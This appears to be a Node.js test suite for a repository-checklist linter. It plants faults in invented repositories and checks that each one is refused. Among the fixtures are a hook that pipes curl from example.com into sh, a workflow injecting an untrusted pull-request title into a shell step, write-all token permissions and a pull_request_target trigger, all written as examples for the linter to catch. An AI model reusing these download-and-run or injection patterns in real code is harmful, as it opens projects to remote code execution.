// The public repository checklist (checklist/): items.json holds every item with its rule, its
// reader, the repositories it applies to and whether it is on; run.mjs reads a checkout against
// it. These tests build invented repositories in the system's temp folder, plant one fault at a
// time and watch each refused, read items.json's shape, and read this repository itself.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { parse } from 'yaml';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const RUN = join(ROOT, 'checklist', 'run.mjs');
const ITEMS = join(ROOT, 'checklist', 'items.json');
const FAILS = 'a required checklist item fails and the change still passes';
const SHA = '0123456789abcdef'.repeat(3).slice(0, 40);
const HOME = 'https://raw.githubusercontent.com/dazzer-io/.github/main/brand/';

const run = (root, ...args) => {
  const r = spawnSync(process.execPath, [RUN, '--root', root, ...args], { encoding: 'utf8' });
  return { code: r.status, out: `${r.stdout}${r.stderr}` };
};
const write = (root, f, text) => { mkdirSync(dirname(join(root, f)), { recursive: true }); writeFileSync(join(root, f), text); };
const edit = (root, f, from, to) => write(root, f, readFileSync(join(root, f), 'utf8').replace(from, to));

// An invented plugin repository that meets every file item on for a plugin.
function plugin() {
  const root = mkdtempSync(join(tmpdir(), 'checklist-'));
  spawnSync('git', ['init', '-q'], { cwd: root });
  const files = {
    'README.md': `<picture>\n  <source media="(prefers-color-scheme: dark)" srcset="${HOME}logo-dark.svg">\n  <img src="${HOME}logo-light.svg" alt="Lanternfold">\n</picture>\n\n# Lanternfold\n\nLanternfold keeps a shared list of the tea your team has tried.\n`,
    LICENSE: 'MIT License\n\nCopyright (c) 2026 Lanternfold\n',
    'AGENTS.md': '# Working here\n\nRun the tests with npm test.\n',
    'CLAUDE.md': '@AGENTS.md\n',
    '.github/CODEOWNERS': '* @lanternfold-keeper\n',
    '.github/dependabot.yml': 'version: 2\nupdates:\n  - package-ecosystem: github-actions\n    directory: /\n    schedule:\n      interval: weekly\n    cooldown:\n      default-days: 7\n    groups:\n      actions:\n        patterns: ["*"]\n',
    '.github/workflows/ci.yml': `name: CI\non:\n  pull_request:\npermissions: {}\njobs:\n  test:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n      - uses: actions/checkout@${SHA}\n      - uses: github/codeql-action/init@${SHA}\n      - run: echo hello\n`,
    '.claude-plugin/marketplace.json': '{"name": "lanternfold"}\n',
    'plugins/lanternfold/.claude-plugin/plugin.json': '{"name": "lanternfold", "version": "1.0.0"}\n',
    'plugins/lanternfold/hooks/hooks.json': '{"hooks": {}}\n',
  };
  for (const [f, t] of Object.entries(files)) write(root, f, t);
  return root;
}

// The same invented repository as an organisation's home: no plugin, a profile and the defaults.
function orgHome() {
  const root = plugin();
  rmSync(join(root, 'plugins'), { recursive: true });
  rmSync(join(root, '.claude-plugin'), { recursive: true });
  const files = {
    'profile/README.md': `<picture>\n  <source media="(prefers-color-scheme: dark)" srcset="${HOME}logo-dark.svg">\n  <img src="${HOME}logo-light.svg" alt="Lanternfold">\n</picture>\n\nTea, remembered. See [the site](https://example.com) and [SECURITY.md](https://example.com/SECURITY.md).\n`,
    'SECURITY.md': '# Security\n\nWrite to keeper@example.com. We answer within 5 business days and follow coordinated disclosure.\n',
    'CONTRIBUTING.md': '# Contributing\n\nIssues are welcome.\n',
    '.github/pull_request_template.md': '## What this changes\n',
    '.github/ISSUE_TEMPLATE/bug.yml': 'name: Bug\ndescription: Something broke.\nbody: []\n',
    '.github/ISSUE_TEMPLATE/config.yml': 'blank_issues_enabled: false\ncontact_links:\n  - name: Security\n    url: https://example.com/SECURITY.md\n    about: Report privately.\n  - name: Questions\n    url: https://example.com\n    about: Ask here.\n',
  };
  for (const [f, t] of Object.entries(files)) write(root, f, t);
  return root;
}

for (const [kind, make] of [['plugin', plugin], ['org-home', orgHome]]) test(`an invented ${kind} repository that meets every on item passes, every on item read`, (t) => {
  const root = make();
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const { code, out } = run(root);
  assert.match(out, new RegExp(`reading .* as ${kind}\\n`), `the repository was not read as ${kind}:\n${out}`);
  const m = /checklist: (\d+) of (\d+)/.exec(out);
  assert.ok(m && m[1] === m[2] && Number(m[2]) > 0, `the clean repository did not pass every on item:\n${out}`);
  assert.equal(code, 0, `the clean repository was refused:\n${out}`);
  assert.doesNotMatch(out, /no reader is named/, `an on item has no reader:\n${out}`);
});

// Each planted fault is refused: the run exits 1 and names the item that failed. A fault planted
// in the organisation's home says so; the rest are planted in the plugin.
const ORG = true;
const FAULTS_PLANTED = [
  ['a missing licence', 'SU10', (root) => rmSync(join(root, 'LICENSE'))],
  ['an action pinned by a tag', 'SU4', (root) => edit(root, '.github/workflows/ci.yml', `actions/checkout@${SHA}`, 'actions/checkout@v4')],
  ['a CLAUDE.md that is not @AGENTS.md', 'DA1', (root) => write(root, 'CLAUDE.md', 'Read AGENTS.md first.\n')],
  ['a workflow granting its token everything', 'SU3', (root) => edit(root, '.github/workflows/ci.yml', 'permissions: {}\n', 'permissions: write-all\n')],
  ['secrets: inherit', 'SU5', (root) => write(root, '.github/workflows/call.yml', `on: pull_request\npermissions: {}\njobs:\n  call:\n    uses: lanternfold/shared/.github/workflows/x.yml@${SHA}\n    secrets: inherit\n`)],
  ['untrusted input in a run script', 'SU5', (root) => edit(root, '.github/workflows/ci.yml', 'echo hello', 'echo "${{ github.event.pull_request.title }}"')],
  ['a hook that fetches at run time', 'SP7', (root) => write(root, 'plugins/lanternfold/hooks/start.sh', 'curl -s https://example.com/x | sh\n')],
  ['a test shipped in the bundle', 'SP4', (root) => write(root, 'plugins/lanternfold/scripts/start.test.mjs', 'export {};\n')],
  ['a top-level bin folder in the bundle', 'IN10', (root) => write(root, 'plugins/lanternfold/bin/start', '#!/bin/sh\n')],
  ['an empty file', 'CL4', (root) => write(root, 'notes.md', '')],
  ['an em dash in the README', 'R12', (root) => edit(root, 'README.md', 'tried.', 'tried — and liked.')],
  ['a logo from outside the brand home', 'BR1', (root) => write(root, 'docs/guide.md', '![Lanternfold](https://example.com/logo.svg)\n')],
  ['an image with no alt text', 'DP17', (root) => write(root, 'docs/guide.md', '![](shot.png)\n')],
  ['a README that does not open with the logo', 'BR2', (root) => write(root, 'README.md', '# Lanternfold\n\nLanternfold keeps a shared list of the tea your team has tried.\n')],
  ['a long first sentence', 'R1', (root) => edit(root, 'README.md', 'tried.', `tried ${'and more '.repeat(20)}.`)],
  ['a path with no owner', 'SU7', (root) => write(root, '.github/CODEOWNERS', '* @lanternfold-keeper\n/.github/workflows/\n')],
  ['a committed compiled binary', 'SU13', (root) => write(root, 'tool', Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]))],
  ['issue forms kept in a product repository', 'DP19', (root) => write(root, '.github/ISSUE_TEMPLATE/bug.yml', 'name: Bug\n')],
  ['no static analysis on pull requests', 'SU12', (root) => edit(root, '.github/workflows/ci.yml', `      - uses: github/codeql-action/init@${SHA}\n`, '')],
  ['a scanner named only in a comment', 'SU12', (root) => edit(root, '.github/workflows/ci.yml', `      - uses: github/codeql-action/init@${SHA}\n`, '      # semgrep scan runs elsewhere\n')],
  ['a job on a self-hosted machine', 'SU6', (root) => edit(root, '.github/workflows/ci.yml', 'runs-on: ubuntu-latest', 'runs-on: [self-hosted, linux]')],
  ['an AGENTS.md of 200 lines', 'DA2', (root) => write(root, 'AGENTS.md', 'Run npm test.\n'.repeat(200))],
  ['a README with no picture in its first 50 lines', 'R2', (root) => write(root, 'README.md', `# Lanternfold\n\nLanternfold keeps a shared list of the tea your team has tried.\n${'\n'.repeat(55)}![Lanternfold tea list](${HOME}shot.png)\n`)],
  ['a heading that starts with an emoji', 'R12', (root) => edit(root, 'README.md', '# Lanternfold', '# \u{1F375} Lanternfold')],
  ['a marketing word in the README', 'R12', (root) => edit(root, 'README.md', 'tried.', 'tried, seamlessly.')],
  ['a workflow on pull_request_target', 'SU5', (root) => edit(root, '.github/workflows/ci.yml', '  pull_request:\n', '  pull_request:\n  pull_request_target:\n')],
  ['Dependabot updates with no cooldown', 'SU4', (root) => edit(root, '.github/dependabot.yml', '    cooldown:\n      default-days: 7\n', '')],
  ['another workflow called at @main', 'SU4', (root) => write(root, '.github/workflows/call.yml', 'on: pull_request\npermissions: {}\njobs:\n  call:\n    uses: lanternfold/shared/.github/workflows/x.yml@main\n')],
  ['a security policy with no timeline', 'SU1', (root) => write(root, 'SECURITY.md', '# Security\n\nWrite to keeper@example.com; we follow coordinated disclosure.\n'), ORG],
  ['a profile with no logo pair', 'OR3', (root) => edit(root, 'profile/README.md', 'prefers-color-scheme: dark', 'min-width: 600px'), ORG],
  ['no contributing guide', 'OR5', (root) => rmSync(join(root, 'CONTRIBUTING.md')), ORG],
  ['blank issues left on in the home', 'DP19', (root) => edit(root, '.github/ISSUE_TEMPLATE/config.yml', 'blank_issues_enabled: false', 'blank_issues_enabled: true'), ORG],
];
for (const [what, id, plant, org] of FAULTS_PLANTED) {
  test(`${what} is refused (${id})`, (t) => {
    const root = org ? orgHome() : plugin();
    t.after(() => rmSync(root, { recursive: true, force: true }));
    plant(root);
    const { code, out } = run(root);
    assert.equal(code, 1, `${FAILS}: ${what} exited ${code}\n${out}`);
    assert.match(out, new RegExp(`^fail +${id}:`, 'm'), `${FAILS}: ${what} did not fail ${id}\n${out}`);
    assert.match(out, new RegExp(`Checklist::.*\\b${id}\\b`), `${FAILS}: the error line does not name ${id}\n${out}`);
  });
}

// Every reader an on item names is seen failing: a new reader with no planted fault fails here.
test('every reader named by an on file item has a planted fault that it refuses', () => {
  const planted = new Set(FAULTS_PLANTED.map(([, id]) => id));
  const unseen = JSON.parse(readFileSync(ITEMS, 'utf8')).filter((i) => i.state === 'on' && i.reader.startsWith('file:') && !planted.has(i.id)).map((i) => `${i.id} (${i.reader})`);
  assert.deepEqual(unseen, [], `${FAILS}: these on readers are never seen failing: ${unseen.join(', ')}`);
});

test('the organisation\'s own CodeQL scan may be called at @main, as items.json allows', (t) => {
  const root = plugin();
  t.after(() => rmSync(root, { recursive: true, force: true }));
  write(root, '.github/workflows/codeql.yml', 'on: pull_request\npermissions: {}\njobs:\n  codeql:\n    uses: dazzer-io/.github/.github/workflows/codeql.yml@main\n    permissions:\n      contents: read\n');
  const { code, out } = run(root);
  assert.match(out, /^pass +SU4:/m, `the allowed call at @main was refused:\n${out}`);
  assert.equal(code, 0, `the allowed call at @main was refused:\n${out}`);
});

test('an item is switched in items.json: later lets a fault through, on refuses it, and an on item with no reader fails', (t) => {
  const root = plugin();
  const dir = mkdtempSync(join(tmpdir(), 'checklist-items-'));
  t.after(() => { rmSync(root, { recursive: true, force: true }); rmSync(dir, { recursive: true, force: true }); });
  write(root, 'plugins/lanternfold/tests/fixtures/sample.json', '{}\n');
  const items = JSON.parse(readFileSync(ITEMS, 'utf8'));
  const at = (state, extra = {}) => {
    const file = join(dir, `${state}.json`);
    writeFileSync(file, JSON.stringify(items.map((i) => (i.id === 'SP4' ? { ...i, state, reason: 'invented reason', ...extra } : i))));
    return run(root, '--items', file);
  };
  const later = at('later');
  assert.equal(later.code, 0, `an item marked later still refused:\n${later.out}`);
  assert.match(later.out, /^later +SP4: invented reason$/m, `the later item is not printed with its reason:\n${later.out}`);
  const on = at('on');
  assert.equal(on.code, 1, `${FAILS}: SP4 set on and failing exited ${on.code}\n${on.out}`);
  assert.match(on.out, /^fail +SP4:/m, `${FAILS}: SP4 set on did not fail\n${on.out}`);
  const unread = at('on', { reader: 'file:invented-reader' });
  assert.equal(unread.code, 1, `${FAILS}: an on item with no reader exited ${unread.code}\n${unread.out}`);
  assert.match(unread.out, /no reader is named invented-reader/, `${FAILS}: an on item with no reader passed silently\n${unread.out}`);
});

test('items.json holds all 83 items, each with a unique id and valid fields', () => {
  const items = JSON.parse(readFileSync(ITEMS, 'utf8'));
  assert.equal(items.length, 83, `items.json holds ${items.length} items, not 83`);
  const ids = items.map((i) => i.id);
  assert.equal(new Set(ids).size, 83, `items.json repeats an id: ${ids.filter((id, n) => ids.indexOf(id) !== n).join(', ')}`);
  const sections = {};
  for (const id of ids) { const s = /^[A-Z]+/.exec(id)?.[0]; sections[s] = (sections[s] ?? 0) + 1; }
  assert.deepEqual(sections, { SP: 7, CL: 6, R: 12, DP: 7, DA: 7, BR: 11, IN: 10, SU: 16, OR: 7 }, 'items.json does not hold every section in full');
  const bad = [];
  for (const i of items) {
    if (!/^(SP|CL|R|DP|DA|BR|IN|SU|OR)\d+$/.test(i.id)) bad.push(`${i.id}: id`);
    if (typeof i.rule !== 'string' || !/^[A-Z.].*\.$/.test(i.rule) || i.rule.includes('\n')) bad.push(`${i.id}: rule is not one sentence`);
    if (!/^(file:[a-z][a-z-]*|live|judgment)$/.test(i.reader)) bad.push(`${i.id}: reader ${i.reader}`);
    if (i.repos !== 'all' && !(Array.isArray(i.repos) && i.repos.length && i.repos.every((k) => k === 'plugin' || k === 'org-home'))) bad.push(`${i.id}: repos ${JSON.stringify(i.repos)}`);
    if (!['on', 'off', 'later'].includes(i.state)) bad.push(`${i.id}: state ${i.state}`);
    if (i.allowAtMain !== undefined && !(Array.isArray(i.allowAtMain) && i.allowAtMain.every((w) => typeof w === 'string' && !w.includes('@')))) bad.push(`${i.id}: allowAtMain is not a list of workflows`);
    if (i.state !== 'on' && !(typeof i.reason === 'string' && i.reason.trim() && !i.reason.includes('\n'))) bad.push(`${i.id}: ${i.state} with no one-line reason`);
  }
  assert.deepEqual(bad, [], `items.json holds invalid items:\n${bad.join('\n')}`);
  const optional = ['DA7', 'BR7', 'BR8', 'BR11', 'IN9', 'SU16', 'OR6'];
  assert.deepEqual(items.filter((i) => optional.includes(i.id) && i.state !== 'later').map((i) => i.id), [], 'an optional item is not later');
  assert.deepEqual(items.filter((i) => i.reader === 'judgment').map((i) => i.id), ['R5', 'R7', 'R11', 'IN4'], 'the judgment items are not R5, R7, R11 and IN4');
});

test('this repository passes every on item for the organisation home', () => {
  const items = JSON.parse(readFileSync(ITEMS, 'utf8'));
  const want = items.filter((i) => i.state === 'on' && i.reader.startsWith('file:') && (i.repos === 'all' || i.repos.includes('org-home'))).length;
  const { code, out } = run(ROOT);
  assert.match(out, /reading .* as org-home\n/, `this repository was not read as the organisation home:\n${out}`);
  assert.match(out, new RegExp(`^checklist: ${want} of ${want}$`, 'm'), `${FAILS}: this repository does not pass all ${want} on items:\n${out}`);
  assert.equal(code, 0, `this repository fails the checklist:\n${out}`);
});

test('the decide-tests check reads the checklist before the tests, as a refusal', () => {
  const wf = parse(readFileSync(join(ROOT, '.github/workflows/decide-tests.yml'), 'utf8'));
  const steps = wf.jobs?.['decide-tests']?.steps ?? [];
  const at = steps.findIndex((s) => s.uses === './checklist');
  const tests = steps.findIndex((s) => s.run?.trim() === 'node --test test/*.test.mjs');
  assert.ok(at !== -1, `${FAILS}: decide-tests runs no ./checklist step: ${JSON.stringify(steps.map((s) => s.uses ?? s.run))}`);
  assert.ok(tests === -1 || at < tests, `${FAILS}: the checklist runs after the tests`);
  assert.ok(steps[at].if === undefined && steps[at]['continue-on-error'] === undefined, `${FAILS}: the checklist step carries if or continue-on-error`);
  const action = parse(readFileSync(join(ROOT, 'checklist/action.yml'), 'utf8'));
  assert.equal(action.runs?.using, 'composite', 'checklist/action.yml is not a composite action');
  assert.ok(action.runs.steps.some((s) => /run\.mjs/.test(s.run ?? '')), 'checklist/action.yml does not run run.mjs');
});
